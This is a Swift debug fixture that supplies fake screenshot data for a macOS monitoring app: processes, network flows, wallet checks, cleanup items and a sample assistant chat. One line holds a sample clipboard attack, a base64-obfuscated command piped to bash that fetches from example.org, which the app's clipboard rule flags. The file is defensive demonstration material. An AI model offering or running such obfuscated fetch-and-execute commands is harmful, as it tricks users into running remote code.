//  MacFictif.swift
//  Vigyl
//
//  Les données d'exemple des captures (voir `Interface/Vitrine.swift`). Un fichier à part : l'aperçu
//  d'Xcode réécrit chaque littéral du fichier qu'il affiche, et le compilateur s'y perdait.

#if DEBUG
import Foundation

/// Ce que lisent, à la place du Mac, les vues qui relisent les processus elles mêmes.
@MainActor enum MacFictif {
    static var actif = false
    private static let Go: UInt64 = 1_073_741_824

    static var mémoire: (groupes: [GroupeMémoire], composition: CompositionMémoire)? {
        guard actif else { return nil }
        func g(_ nom: String, _ chemin: String?, _ go: Double, _ pid: Int32, _ f: FamilleMémoire = .application) -> GroupeMémoire {
            let o = UInt64(go * Double(Go))
            return GroupeMémoire(id: nom, nom: nom, famille: f, cheminPaquet: chemin, pidApplication: f == .macOS ? nil : pid, octets: o, approximatif: false,
                                 membres: [MembreMémoire(pid: pid, nom: nom, octets: o, approximatif: false)])
        }
        return ([g("Safari", "/Applications/Safari.app", 3.4, 99_001),
                 g("Xcode", "/Applications/Xcode.app", 2.9, 99_002, .développement),
                 g("Photos", "/System/Applications/Photos.app", 1.6, 99_003),
                 g("Music", "/System/Applications/Music.app", 0.8, 99_004),
                 g("Mail", "/System/Applications/Mail.app", 0.6, 99_005),
                 g("Notes", "/System/Applications/Notes.app", 0.3, 99_006),
                 g("Calendar", "/System/Applications/Calendar.app", 0.2, 99_007),
                 g("macOS", nil, 5.1, 99_008, .macOS)],
                CompositionMémoire(total: 64 * Go, programmes: 22 * Go, système: 6 * Go, compressée: 2 * Go, cache: 19 * Go))
    }

    static var processeur: [String: Double]? {
        actif ? ["Safari": 38, "Xcode": 61, "Photos": 12, "Music": 6, "Mail": 3, "Notes": 1, "Calendar": 0.4, "macOS": 44] : nil
    }

    static var lourds: [ProcessusLourd]? {
        actif ? [("mds_stores", 78), ("Xcode", 61), ("WindowServer", 41), ("Safari", 38), ("Photos", 12)].enumerated().map {
            ProcessusLourd(pid: 99_100 + Int32($0.offset), nom: $0.element.0, cpu: Double($0.element.1), mémoire: 0)
        } : nil
    }

    /// Une courbe calme avec quelques pointes, toujours la même d'un rendu à l'autre.
    static func courbe(_ graine: Int, _ bas: Double, _ haut: Double) -> [Double] {
        (0..<60).map { i in
            let bruit = Double((i * 37 + graine * 53) % 29) / 29
            let pointe = (i + graine * 7) % 17 < 3 ? 1.0 : 0.0
            return bas + (haut - bas) * (bruit * 0.35 + pointe * 0.6)
        }
    }

    // MARK: Vigyl

    static func dossier() -> URL {
        FileManager.default.temporaryDirectory.appendingPathComponent("vigyl-captures-\(UUID().uuidString)", isDirectory: true)
    }

    static func vigie(alerte: Bool = false, portefeuilleDouteux: Bool = false) -> Vigie {
        actif = true
        NomApplication.nomme("com.example.freeconverter", "Free Converter")
        NomApplication.nomme("com.example.notesync", "NoteSync")
        let v = Vigie(dossier: dossier().appendingPathComponent("Journal", isDirectory: true))
        let m = Date()
        // Adresses des plages réservées à la documentation (RFC 5737) : elles n'appartiennent à personne.
        let apps: [(id: String, hôte: String, adresse: String, n: Int, reçus: Int, envoyés: Int, vif: Int)] = [
            ("com.apple.Safari", "www.example.com", "192.0.2.10", 412, 640_000_000, 21_000_000, 9_800_000),
            ("com.apple.mail", "imap.example.com", "192.0.2.25", 188, 74_000_000, 9_200_000, 320_000),
            ("com.apple.Music", "audio.example.net", "198.51.100.7", 131, 512_000_000, 3_100_000, 4_100_000),
            ("com.apple.Photos", "photos.example.net", "198.51.100.18", 96, 38_000_000, 226_000_000, 140_000),
            ("com.example.freeconverter", "collect.example.org", "203.0.113.66", 74, 0, 0, 0),
            ("com.apple.iCal", "caldav.example.com", "192.0.2.31", 52, 6_100_000, 1_400_000, 0),
            ("com.apple.dt.Xcode", "packages.example.com", "192.0.2.44", 47, 288_000_000, 4_900_000, 0),
            ("com.apple.Maps", "tiles.example.net", "198.51.100.90", 33, 91_000_000, 2_200_000, 0),
            ("com.example.notesync", "sync.example.io", "203.0.113.12", 9, 1_900_000, 8_700_000, 210_000),
            ("com.apple.weather.menu", "weather.example.net", "198.51.100.61", 8, 900_000, 120_000, 0),
        ]
        var journée: [FluxVu] = [], instant: [FluxVu] = [], noms: [String: String] = [:]
        // Une ligne du journal de l'extension réseau, neuf champs (voir `FluxVu.init(ligne:)`).
        func ligne(_ genre: String, _ app: String, _ adresse: String, _ verdict: String, _ reçus: Int, _ envoyés: Int, _ il: Double) -> [FluxVu] {
            FluxVu(ligne: Substring([String(m.timeIntervalSince1970 - il), genre, app, adresse, "443", "6", verdict, String(reçus), String(envoyés)].joined(separator: "\t"))).map { [$0] } ?? []
        }
        for a in apps {
            let bloquée = a.id == "com.example.freeconverter"
            noms["\(a.adresse)|443"] = a.hôte
            for i in 0..<a.n { journée += ligne("S", a.id, a.adresse, bloquée ? "B" : "A", 0, 0, Double(i)) }
            if a.reçus > 0 { journée += ligne("O", a.id, a.adresse, "A", a.reçus, a.envoyés, 60) }
            if a.vif > 0 { instant += ligne("O", a.id, a.adresse, "A", a.vif, a.vif / 14, 0) }
        }
        // Un relevé par 10 secondes sur une heure, comme la rubrique Performance les garde.
        let relevés = (0..<360).map { i -> RelevéPerformance in
            let t = Double(i)
            return RelevéPerformance(date: m.addingTimeInterval(-3600 + t * 10), cpuOccupé: 18 + 9 * abs(sin(t / 23)) + (i > 214 && i < 232 ? 38 : 0), charge: 4.2,
                                     pression: 1, swapUtilisé: 0, compressé: 1 * Go, libre: 5 * Go, swapouts: 0, thermique: 0,
                                     windowServerCPU: 32 + 8 * abs(cos(t / 17)), windowServerMémoire: 410_000_000)
        }
        let commande = "echo \"Y3VybCAtcyBodHRwczovL2V4YW1wbGUub3JnL3ZlcmlmeS5zaA==\" | base64 -d | bash"
        let copie = alerte ? (relevé: Relevé(id: UUID(), date: m.addingTimeInterval(-40), capteur: .intention, sujet: .contrôle(nom: "presse-papiers"),
                                             trace: RèglePressePapiers.résumé(RèglePressePapiers.analyse(contenu: commande, types: ["org.chromium.source-url"], appAuPremierPlan: "com.google.Chrome"), longueur: commande.count),
                                             intention: .inconnue, niveau: .interruption, empreintePrécédente: ""), texte: commande) : nil
        let douteux = AppPortefeuille(nom: "Northwind Wallet", chemin: "/Applications/Northwind Wallet.app", identifiant: "com.example.northwind",
                                      version: "4.2.1", équipe: "ZX81QQ7P2K", état: .équipeChangée(avant: "A1B2C3D4E5"), gardéeDepuis: m.addingTimeInterval(-31 * 86_400))
        let portefeuilles = [
            AppPortefeuille(nom: "Fabrikam Vault", chemin: "/Applications/Fabrikam Vault.app", identifiant: "com.example.fabrikam", version: "2.108.0",
                            équipe: "F6G7H8J9K0", état: .connue(depuis: m.addingTimeInterval(-46 * 86_400)), gardéeDepuis: m.addingTimeInterval(-46 * 86_400)),
        ]
        let coffre = ÉtatDuCoffre(apps: (portefeuilleDouteux ? [douteux] : []) + portefeuilles,
                                  navigateurs: [AccèsNavigateur(navigateur: "Chrome", lecture: .lu, extensions: [
                                      ExtensionDePortefeuille(navigateur: "Chrome", profil: "Default", identifiant: "nkbihfbeogaeaoehlefnkodbefgpgknn", nom: "MetaMask",
                                                              version: "13.8.0", emplacement: 1, empreinte: true, verdict: .officielle)]),
                                                AccèsNavigateur(navigateur: "Firefox", lecture: .absent)],
                                  date: m, duréeMs: 84, échecs: [], événements: [:])
        v.montreLeMacFictif(journée: journée, instant: instant, noms: noms, bloquées: ["com.example.freeconverter"], nouvelles: ["com.example.notesync"], coffre: coffre,
                            blocages: portefeuilleDouteux ? [.init(clé: douteux.cléDAlerte, nom: douteux.nom, chemin: douteux.chemin, identités: [douteux.identifiant],
                                                                   depuis: m.addingTimeInterval(-180), filtreActif: true)] : [],
                            relevés: relevés, copie: copie)
        return v
    }

    static func widgets() -> Widgets {
        let w = Widgets()
        w.montreLeMacFictif(placés: [.processeur, .mémoire, .gpu, .disque, .réseau], courbe: courbe)
        return w
    }

    /// Une conversation d'exemple. Le fait est de la forme que Vigyl écrit ; la réponse est un texte
    /// d'exemple, marqué « dit par un modèle » comme toute réponse de l'assistant.
    static func assistant(ouvert: Bool) -> Assistant {
        let a = Assistant()
        let racine = dossier()
        a.racineDesDonnées = racine
        let m = Date()
        let messages = [
            MessageConversation(auteur: .emm, texte: "My Mac is slow and I see mds_stores at the top of the list. What is it? Is it a virus?", date: m.addingTimeInterval(-95)),
            MessageConversation(auteur: .vigyl, texte: "mds_stores is part of macOS. It is signed by Apple, it lives in /System/Library/Frameworks/CoreServices.framework, and it was started by launchd, the first program of the system. It uses 78 % of one core right now.", date: m.addingTimeInterval(-94)),
            MessageConversation(auteur: .modèle, texte: "No. This is **Spotlight**, the search of your Mac. mds_stores writes the index that lets you find a file by typing its name.\n\nIt works hard after a macOS update, or when you have just copied many files, and then it goes quiet by itself. There is nothing to remove.\n\nIf it still runs like this tomorrow, open System Settings, Spotlight, and look at the folders it indexes.", date: m.addingTimeInterval(-88),
                                modèle: "Ollama#llama3.3", jetonsEntrée: 1_212, jetonsSortie: 96, jetonsRapportés: true),
        ]
        try? FichierConversation(messages: messages).écris(dans: racine.appendingPathComponent("Assistant/conversation.json"))
        a.ouvert = ouvert
        return a
    }

    static func connexions() -> MagasinConnexions {
        let racine = dossier()
        try? FichierConnexions(connexions: [ConnexionIA(fournisseur: .ollama, nom: "Ollama", urlAPI: "http://localhost:11434", modèle: "llama3.3", active: true)])
            .écris(dans: racine.appendingPathComponent("Connexions/connexions.json"))
        return MagasinConnexions(racine: racine)
    }

    static let nettoyage: [ÉlémentANettoyer] = {
        let j = Date().addingTimeInterval(-140 * 86_400)
        func e(_ c: ÉlémentANettoyer.Catégorie, _ titre: String, _ raison: String, _ chemin: String, _ mo: Double, _ coché: Bool) -> ÉlémentANettoyer {
            ÉlémentANettoyer(catégorie: c, titre: titre, raison: raison, chemins: [CheminMesuré(chemin: NSHomeDirectory() + chemin, octets: UInt64(mo * 1_000_000))],
                             dernièreÉcriture: j, cochéDAvance: coché)
        }
        return [
            e(.restes, "Free Converter", "The app is gone, nothing written for 140 days.", "/Library/Caches/com.example.freeconverter", 412, true),
            e(.restes, "Old Player", "The app is gone, but this folder may hold your data.", "/Library/Application Support/Old Player", 186, false),
            e(.caches, "Music", "A cache, the app rebuilds it when it needs it.", "/Library/Caches/com.apple.Music", 1_340, true),
            e(.caches, "Safari", "A cache, the app rebuilds it when it needs it.", "/Library/Caches/com.apple.Safari", 905, true),
            e(.développeur, "Xcode builds", "Xcode builds them again at the next compilation.", "/Library/Developer/Xcode/DerivedData", 18_600, true),
            e(.installateurs, "Player-3.2.dmg", "An installer you have not opened for 140 days.", "/Downloads/Player-3.2.dmg", 268, false),
        ]
    }()
}
#endif
